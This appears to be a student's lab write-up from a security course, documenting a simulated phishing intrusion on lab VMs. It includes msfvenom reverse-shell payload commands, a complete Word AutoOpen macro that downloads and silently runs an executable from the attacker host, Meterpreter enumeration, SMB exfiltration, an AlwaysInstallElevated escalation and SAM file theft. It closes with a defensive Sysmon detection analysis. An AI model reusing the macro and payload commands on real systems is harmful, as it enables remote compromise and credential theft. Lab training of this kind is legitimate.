# SEC 335 - Week 6 - 10/04/2026

<h1> Phase 0: RAT Development </h1>
<h3> Objective: Create a malicious macro in Microsoft Word that downloads and executes a payload, demonstrating the technique threat actors use in phishing campaigns.
</h3>

<h1> Phase 0: Documentation </h1>

<h3> RAT 1</h3>
<img width="1162" height="610" alt="image" src="https://github.com/user-attachments/assets/17c60193-f6e7-41c2-a98a-aca668bd2e21" />

This screenshot shows the "rat1.exe" being created with the command as shown below:
 
```shell

msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.34 LPORT=12001 -f exe -o rat1.exe

```

<h3> RAT 2</h3>
<img width="1294" height="667" alt="image" src="https://github.com/user-attachments/assets/67b6f297-505f-4577-8978-ec236ae7a705" />
This screenshot shows the "rat2.exe" being created with the command as shown below:

```shell

msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.34 LPORT=12002 -f exe -o rat2.exe

```

<h3> Setting up listener </h3>

<img width="907" height="380" alt="image" src="https://github.com/user-attachments/assets/50ebd82c-993b-4e3e-9ceb-b4705b0a7b19" />
This screenshot shows the metasploit listener being set up for when the Windows VM runs the Microsoft Word Macro and downloads the rat. 
The commands used to configure the listener are listed below. 

```shell

msfconsole

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.34
set LPORT 12001
run

```

<h1> Phase 1: RAT Development </h1>
<h3> Objective: Establish a foothold on the Windows 10 target as the user champuser, simulating a social engineering attack vector where a malicious Microsoft Word document triggers an automatic download and execution of the RAT.
</h3>

<h1> Phase 1: Documentation </h1>
<h3> Exfiltrating RAT 1</h3>
<img width="645" height="471" alt="image" src="https://github.com/user-attachments/assets/7858272e-9f5c-470e-9ff8-e3230f00d599" />
This screenshot shows the "rat1.exe" file being served using the python3 command. The command used is listed below:

```shell
python3 -m http.server 8000
```

<img width="1283" height="882" alt="image" src="https://github.com/user-attachments/assets/3fff000b-6086-4848-9d0c-298930c19f32" />
This screenshot shows the Microsoft Word macro being configured to use the "rat1.exe". The full contents of the macro is listed below:

```Macro

Sub AutoOpen()
    Dim objShell As Object
    Dim objHTTP As Object
    Dim objStream As Object
    Dim strPath As String
    Dim strURL As String
    
    ' --- CONFIGURATION ---
    ' REPLACE THIS WITH YOUR ACTUAL IP ADDRESS AND RAT NAME
    strURL = "http://10.0.17.34:8000/rat1.exe"
    strPath = Environ("USERPROFILE") & "\Documents\launcher.exe"
    ' ---------------------

    ' 1. Validate URL
    If InStr(strURL, "YOUR_ACTUAL_IP") > 0 Then
        MsgBox "ERROR: You must replace YOUR_ACTUAL_IP with your real IP address.", vbCritical
        Exit Sub
    End If
    
    On Error GoTo ErrHandler
    
    ' 2. Download File
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", strURL, False
    objHTTP.Send
    
    If objHTTP.Status <> 200 Then
        MsgBox "Download Failed. HTTP Status: " & objHTTP.Status, vbCritical
        Exit Sub
    End If
    
    ' 3. Save File
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1 ' adTypeBinary
    objStream.Open
    objStream.Write objHTTP.ResponseBody
    objStream.Position = 0
    objStream.SaveToFile strPath, 2 ' adSaveCreateOverWrite
    objStream.Close
    
    ' 4. Verify File Exists
    If Dir(strPath) = "" Then
        MsgBox "CRITICAL: File was not saved to disk.", vbCritical
        Exit Sub
    End If
    
    ' 5. Run File
    Set objShell = CreateObject("WScript.Shell")
    ' Use cmd /c to ensure proper batch execution
    objShell.Run "cmd /c """ & strPath & """", 0, False
    
    Exit Sub

ErrHandler:
    MsgBox "ERROR " & Err.Number & ": " & Err.Description, vbCritical
End Sub

```

<img width="725" height="698" alt="image" src="https://github.com/user-attachments/assets/01d14df4-31b5-40e4-bda8-7e3ff63dc50f" />
This screenshot shows the "Week6_WordDoc.docx" being ran using the start winword command which opens the "Week6_WordDoc.docx" file in Microsoft Word. Once open, the macro initiates, and the "rat1.exe" is downloaded and changed to "launcher.exe" which then connects the Windows VM to the Linux VM.

<img width="920" height="572" alt="image" src="https://github.com/user-attachments/assets/59d036de-d6ee-490c-b395-89beb429d8c3" />
This screenshot shows the Windows VM successfully downloading "rat1.exe" shown in the Linux VM.

<img width="1603" height="447" alt="image" src="https://github.com/user-attachments/assets/5c6371dd-bbdd-4539-9367-686a38803922" />
This screenshot shows the successful connection and session opening from the Windows VM on the Kali VM. 

<h1> Phase 2: Host Enumeration and Data Staging </h1>
<h3> Objective: Perform comprehensive reconnaissance on the Windows 10 host using a mix of Meterpreter modules and custom scripting.
</h3>

<h1> Phase 2: Documentation </h1>
<img width="1562" height="984" alt="image" src="https://github.com/user-attachments/assets/afdb08e0-703d-4519-9928-97df5c73abd0" />
This image shows the "getuid" command being ran to show the successful server username of "Desktop-64LA2VE\champuser". 

| Meterpreter Module         | Command                                        | Information Retrieved                                |
| -------------------------- | ---------------------------------------------- | ---------------------------------------------------- |
| Share Enumeration          | `run post/windows/gather/enum_shares`          | Windows network shares                               |
| Patch Enumeration          | `run post/windows/gather/enum_patches`         | Installed Windows patches and updates                |
| Service Enumeration        | `run post/windows/gather/enum_services`        | Windows services and their configurations            |
| Logged-On User Enumeration | `run post/windows/gather/enum_logged_on_users` | Current and recently logged-on users                 |
| Application Enumeration    | `run post/windows/gather/enum_applications`    | Installed applications and versions                  |

<h2> 1. Network Shares </h2>
<img width="992" height="489" alt="image" src="https://github.com/user-attachments/assets/a8862834-57e4-4297-b608-4bfa5acc2505" />

```shell
run post/windows/gather/enum_shares
```
No network shares were found from running this Metasploit module. 

<h2> 2. Installed Patches </h2>
<img width="1170" height="426" alt="image" src="https://github.com/user-attachments/assets/712172e9-5872-4fcd-a3e6-7f652e73b000" />

```shell
run post/windows/gather/enum_patches
```
Running the "enum_patches" Metasploit module came back with successfully shown installation dates for the patches.


<h2> 3. Windows Services </h2>
<img width="1598" height="873" alt="image" src="https://github.com/user-attachments/assets/7735bd30-a8d4-4e41-858e-7a625d8dd3e3" />

```shell
run post/windows/gather/enum_services
```
Running the "enum_services" command showed the Windows services and their configurations    

<h2> 4. Logged-On Users </h2>
<img width="1220" height="806" alt="image" src="https://github.com/user-attachments/assets/92ae15b8-259d-402e-bfae-4edacb54249a" />

```shell
run post/windows/gather/enum_logged_on_users
```
Running the "enum_logged_on_users" Metasploit command shows the logged Current and recently logged-on users.   

<h2> 5. Installed Applications </h2>
<img width="1284" height="944" alt="image" src="https://github.com/user-attachments/assets/388a24e8-e5b6-45c5-a208-d6f438e97f5c" />

```shell
run post/windows/gather/enum_applications
```
Running the "enum_applications" Metasploit command shows installed applications and versions  

<h3> Running Enumeration.ps1 </h3>
<img width="1063" height="677" alt="image" src="https://github.com/user-attachments/assets/90cb0388-91b9-4d5c-a3a1-17c72cec62f1" />
This screenshot shows the previously created enumeration.ps1 script being ran through the Kali VM on the Windows system as requested. 


<h3>   </h3>
<img width="643" height="436" alt="image" src="https://github.com/user-attachments/assets/da071dad-a09b-4cab-b520-766999a8730e" />

This screenshot shows the outputs of running enumeration.ps1 inside of the C:\temp directory. 

<h2> Compression and Exfiltration of "enumeration.ps1" Enumerated Information </h2>
<img width="1276" height="613" alt="image" src="https://github.com/user-attachments/assets/3bdc3bd0-7995-44a4-9919-277b7ead3159" />
This screenshot shows the "Compress-Archive" command being used to compress the contents of the C:\temp directory into "firstcampaign.zip", the full command is shown below:

```shell
powershell -Command "Compress-Archive -Path C:\temp\*.txt -Destination Path C:\temp\firstcampaign.zip - Force"

```

<img width="1186" height="481" alt="image" src="https://github.com/user-attachments/assets/4ffb1bb2-0121-45b1-a373-b5efd5549fdc" />

This screenshot, (although not requested,) shows the use of the download command to download the firstcampaign.zip file. This does use Http/Https, however this was done for testing purposes. 

<h1> Phase 3: Non-Standard Data Exfiltration - (SMB) </h1>
<h3> Objective: Exfil the consolidated log file using a protocol other than HTTP/HTTPS to evade standard network monitoring. Note, other than HTTPS doesn’t mean you can’t use OpenSSL/TLS.
</h3>

<h1> Phase 3: Documentation </h1>
<img width="1107" height="650" alt="image" src="https://github.com/user-attachments/assets/8c5cae7e-9cd1-42a0-8326-8852fd6f15f0" />

This screenshot shows the SMB server being setup to use the champuser account using a password which has been blocked out. 

<img width="918" height="615" alt="image" src="https://github.com/user-attachments/assets/a145cf72-552b-479e-a2f4-3601f8976e2a" />

This screenshot shows the previously staged "firstcampaign.zip" file being copied from the Windows VM to the chosen destination on the Kali VM. this process uses SMB. Additionally, the blocked off section needed the champuser account passwords, which is reason for the red rectangles. 

<img width="1344" height="823" alt="image" src="https://github.com/user-attachments/assets/04c02c7b-986e-4d86-8fa3-64a163c60189" />

This screenshot shows the "firstcampaign.zip" file present on the Kali Linux VM after the use of SMB. This screenshot additionally shows the "firstcampaign.zip" being unzipped. 

<img width="1288" height="483" alt="image" src="https://github.com/user-attachments/assets/726ee99b-1cf6-4b4d-8a77-3d20e51c00f8" />

This screenshot shows the unzipped "firstcampaign.zip"'s contents and the file "01-whoami.txt" is used to show the "firstcampaign.zip"'s contents are legible. 


<h1> Phase 4:  Local Privilege Escalation (LPE) </h1>
<h3> Objective: Identify a local vulnerability, exploit it to gain SYSTEM privileges, and verify access from the attacker's machine. </h3>

<h1> Phase 4: Documentation </h1>
<img width="1571" height="939" alt="image" src="https://github.com/user-attachments/assets/efdba3c8-e9c8-4b03-b73f-d33f677604b4" />

This screenshot shows the Metasploit exploit suggester being ran, as well as the chosen exploit that is targetable according to Metasploit. The command used to run the Metasploit exploit suggester is listed below:

```shell

run post/multi/recon/local_exploit_suggester

```

<img width="1197" height="700" alt="image" src="https://github.com/user-attachments/assets/13ca80dc-3770-4067-b2a0-c88292bc071d" />

This screenshot shows the "always_install_elevated" vulnerability being exploited through the use of the command as shown below:

```shell

use exploit/windows/local/always_install_elevated

set session 1

set LHOST 10.0.17.34

set LPORT 12003

run

```


<img width="898" height="496" alt="image" src="https://github.com/user-attachments/assets/f8d55927-e2d5-4328-aff7-47f81e20f1aa" />

This command shows the Powershell command ran to create a shadowcopy. The using the command "C:\windows\sysnative\vssadmin.exe list shadows" the shadow copy was visible. 


<h1> Phase 4: Extra Credit </h1>

<img width="1184" height="436" alt="image" src="https://github.com/user-attachments/assets/c49eb358-e062-464c-b3b0-1c45750bf794" />

This screenshot shows the file location of the shadowcopy being symbolic linked to C:\shadowcopy_link. This makes obtaining the shadowcopy exceptionally easier, however the creation of the symbolic link does make the evidence of performing this exploit more apparent.  


<img width="1597" height="1004" alt="image" src="https://github.com/user-attachments/assets/68ea3179-4c84-4f76-96ab-0b440604faf7" />

The C:\shadowcopy\link\Windows\System32\config\SAM file is then downloaded onto the Kali Linux VM. 

<img width="1589" height="903" alt="image" src="https://github.com/user-attachments/assets/6c1ef4a5-0e2d-4499-a7f8-2d981bf84374" />

Using Vi to then view the SAM file results in the Security Account Manager file showing a lot of "^@"'s which represent spaces, making the raw file hard to read. 

<h1> Phase 5: Log Analysis and Detection Evasion Review </h1>
<h3> Objective: Analyze Windows Sysmon logs to identify all executions related to this exercise and assess detection coverage. </h3>

| Timestamp (UTC)     | Process          | Parent Process   | Command Line                                                                                  | Significance                                     |
| ------------------- | ---------------- | ---------------- | --------------------------------------------------------------------------------------------- | ------------------------------------------------ |
| 2026-09-19 19:55:58 | `powershell.exe` | `powershell.exe` | `-ExecutionPolicy Bypass -File C:\temp\enumeration.ps1`                                       | Custom enumeration script execution              |
| 2026-09-19 19:55:59 | `whoami.exe`     | `powershell.exe` | `whoami /all`                                                                                 | User/security-context enumeration                |
| 2026-09-19 19:56:01 | `tasklist.exe`   | `powershell.exe` | `tasklist /v`                                                                                 | Process enumeration                              |
| 2026-09-19 19:56:01 | `NETSTAT.EXE`    | `powershell.exe` | `netstat -ano`                                                                                | Network connection enumeration                   |
| 2026-09-19 19:56:01 | `net.exe`        | `powershell.exe` | `net user`                                                                                    | Local user enumeration                           |
| 2026-09-19 19:56:01 | `ipconfig.exe`   | `powershell.exe` | `ipconfig /all`                                                                               | Network configuration enumeration                |
| 2026-09-19 19:56:01 | `systeminfo.exe` | `powershell.exe` | `systeminfo`                                                                                  | System information enumeration                   |
| 2026-10-04 19:08:58 | `pnputil.exe`    | `launcher.exe`   | `pnputil.exe /enum-drivers`                                                                   | Child process of the initial payload             |
| 2026-10-04 19:08:59 | `powershell.exe` | `launcher.exe`   | `powershell.exe -EncodedCommand ...`                                                          | Encoded PowerShell launched by payload           |
| 2026-10-04 19:09:13 | `cmd.exe`        | `launcher.exe`   | `cmd.exe /c "echo. \| powershell get-host"`                                                   | Payload spawned command shell/PowerShell         |
| 2026-10-04 19:14:27 | `msiexec.exe`    | `launcher.exe`   | `msiexec.exe /quiet /package ...SeTDZNnpTXo.msi`                                              | Windows Installer execution associated with LPE  |
| 2026-10-04 19:14:27 | `msiexec.exe`    | `services.exe`   | `C:\Windows\system32\msiexec.exe /V`                                                          | SYSTEM-level Windows Installer process           |
| 2026-10-04 19:14:27 | `MSIB0BD.tmp`    | `msiexec.exe`    | `"C:\Windows\Installer\MSIB0BD.tmp"`                                                          | SYSTEM child of the installer                    |
| 2026-10-04 19:16:50 | `cmd.exe`        | `MSIB0BD.tmp`    | `cmd.exe`                                                                                     | SYSTEM command shell spawned during exploitation |
| 2026-10-04 19:22:21 | `whoami.exe`     | `cmd.exe`        | `whoami`                                                                                      | Explicit verification of SYSTEM                  |
| 2026-10-04 19:23:52 | `vssadmin.exe`   | `cmd.exe`        | `C:\windows\Sysnative\vssadmin.exe list shadows`                                              | SYSTEM access to Volume Shadow Copy              |
| 2026-10-04 19:38:23 | `vssadmin.exe`   | `cmd.exe`        | `vssadmin create shadow /for=C:`                                                              | Shadow copy creation attempt                     |
| 2026-10-04 19:42:57 | `WMIC.exe`       | `cmd.exe`        | `wmic shadowcopy call create volume=C:\\`                                                     | Shadow copy creation as SYSTEM                   |
| 2026-10-04 19:45:32 | `vssadmin.exe`   | `cmd.exe`        | `C:\windows\sysnative\vssadmin.exe list shadows`                                              | SYSTEM verification of shadow copies             |


## 2. What was detected

The Sysmon log successfully recorded the important process activity because **Sysmon Event ID 1 records process creation**, including the executable, parent process, command line, user, and integrity level.

The initial payload activity was particularly visible. At `19:08:58–19:09:19`, `launcher.exe` spawned `pnputil.exe`, `cscript.exe`, PowerShell, and `cmd.exe`. One PowerShell process used an `-EncodedCommand`, which is a particularly useful detection opportunity.

The privilege-escalation activity was also clearly visible. At `19:14:27`, `launcher.exe` started `msiexec.exe`, followed by SYSTEM-level `msiexec.exe`, `MSIB0BD.tmp`, and eventually SYSTEM command shells. This provides a strong process lineage for the AlwaysInstallElevated exploitation.

The eventual SYSTEM verification is especially clear:

```text
whoami
```

was executed by a command shell running as:

```text
NT AUTHORITY\SYSTEM
```

The subsequent `vssadmin.exe` and `WMIC.exe` events were also recorded as SYSTEM processes.

## 3. Detection analysis

### Initial payload

**Likely detectable.**

The combination of:

```text
launcher.exe
    ↓
powershell.exe -EncodedCommand
```

is highly suspicious. A standard enterprise detection could alert on encoded PowerShell combined with an unusual parent process.

The `launcher.exe` parent relationship is particularly valuable because legitimate PowerShell activity normally has a different process lineage.

### Enumeration

**Detectable, but potentially noisy.**

Commands such as:

```text
whoami /all
systeminfo
tasklist /v
netstat -ano
net user
ipconfig /all
```

are legitimate Windows administration commands, so individually they can generate false positives.

However, several of them being executed rapidly by the same PowerShell process is much more suspicious.

A behavioral rule could correlate multiple discovery commands from the same user/process within a short period.

### Privilege escalation

**Strongly detectable.**

The sequence:

```text
launcher.exe
    ↓
msiexec.exe
    ↓
MSIB0BD.tmp
    ↓
cmd.exe
```

followed by SYSTEM-level execution is highly suspicious.

The transition from:

```text
DESKTOP-64LA2VE\champuser
```

to:

```text
NT AUTHORITY\SYSTEM
```

is also an important detection signal.

### VSS activity

**Strongly detectable.**

The following command is particularly important:

```text
vssadmin create shadow /for=C:
```

and the later:

```text
wmic shadowcopy call create volume=C:\
```

are both strong indicators of unusual Volume Shadow Copy activity.

The extra-credit `robocopy` operation is even more suspicious:

```text
robocopy "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy2\" C:\vss_extracredit /E /R:1 /W:1
```

This directly shows copying data from the shadow-copy volume.

## 4. What Sysmon did not directly show



## 5. Detection improvement

Use **process-chain correlation rather than single-command detection**.

For example, instead of only alerting on PowerShell, an enterprise detection could correlate:

```text
Unusual executable
        ↓
PowerShell -EncodedCommand
        ↓
System discovery commands
        ↓
msiexec.exe
        ↓
SYSTEM cmd.exe
        ↓
vssadmin.exe / WMIC shadowcopy
```

This would substantially reduce false positives while making the overall attack chain much easier to detect.


## Phase 5: Log Analysis

Sysmon Event ID 1 process-creation events were collected from the `Microsoft-Windows-Sysmon/Operational` log. The resulting XML contained process names, parent processes, command lines, users, and integrity levels.

The logs provided evidence of activity from multiple phases of the operation. During enumeration, the custom PowerShell script launched commands including `whoami`, `tasklist`, `netstat`, `net user`, `ipconfig`, and `systeminfo`. These commands were executed by PowerShell under the `champuser` account.

The initial payload activity was also visible in the logs. The process `launcher.exe` spawned several child processes, including `pnputil.exe`, `cscript.exe`, PowerShell, and `cmd.exe`. One of the PowerShell processes used an encoded command, providing a useful indicator of suspicious execution.

The privilege-escalation activity was clearly recorded. `launcher.exe` launched `msiexec.exe`, which subsequently created SYSTEM-level processes including `MSIB0BD.tmp` and command shells. A later `whoami` execution was recorded under `NT AUTHORITY\SYSTEM`, confirming successful privilege escalation.

The Volume Shadow Copy activity was also visible. SYSTEM-level `vssadmin.exe` and `WMIC.exe` processes were recorded creating and listing shadow copies. The extra-credit activity was also captured when `Robocopy.exe` copied data from `HarddiskVolumeShadowCopy2` into `C:\vss_extracredit`.

Most of the process activity would be detectable using standard enterprise process-monitoring rules. Encoded PowerShell, unusual parent-child relationships involving `launcher.exe`, SYSTEM-level `msiexec.exe` activity, and the use of `vssadmin.exe` or `WMIC.exe` to create shadow copies are particularly strong indicators.

The basic enumeration commands are more difficult to detect individually because they are legitimate Windows administrative tools. However, correlating multiple discovery commands executed by the same process within a short period would make the activity more suspicious.


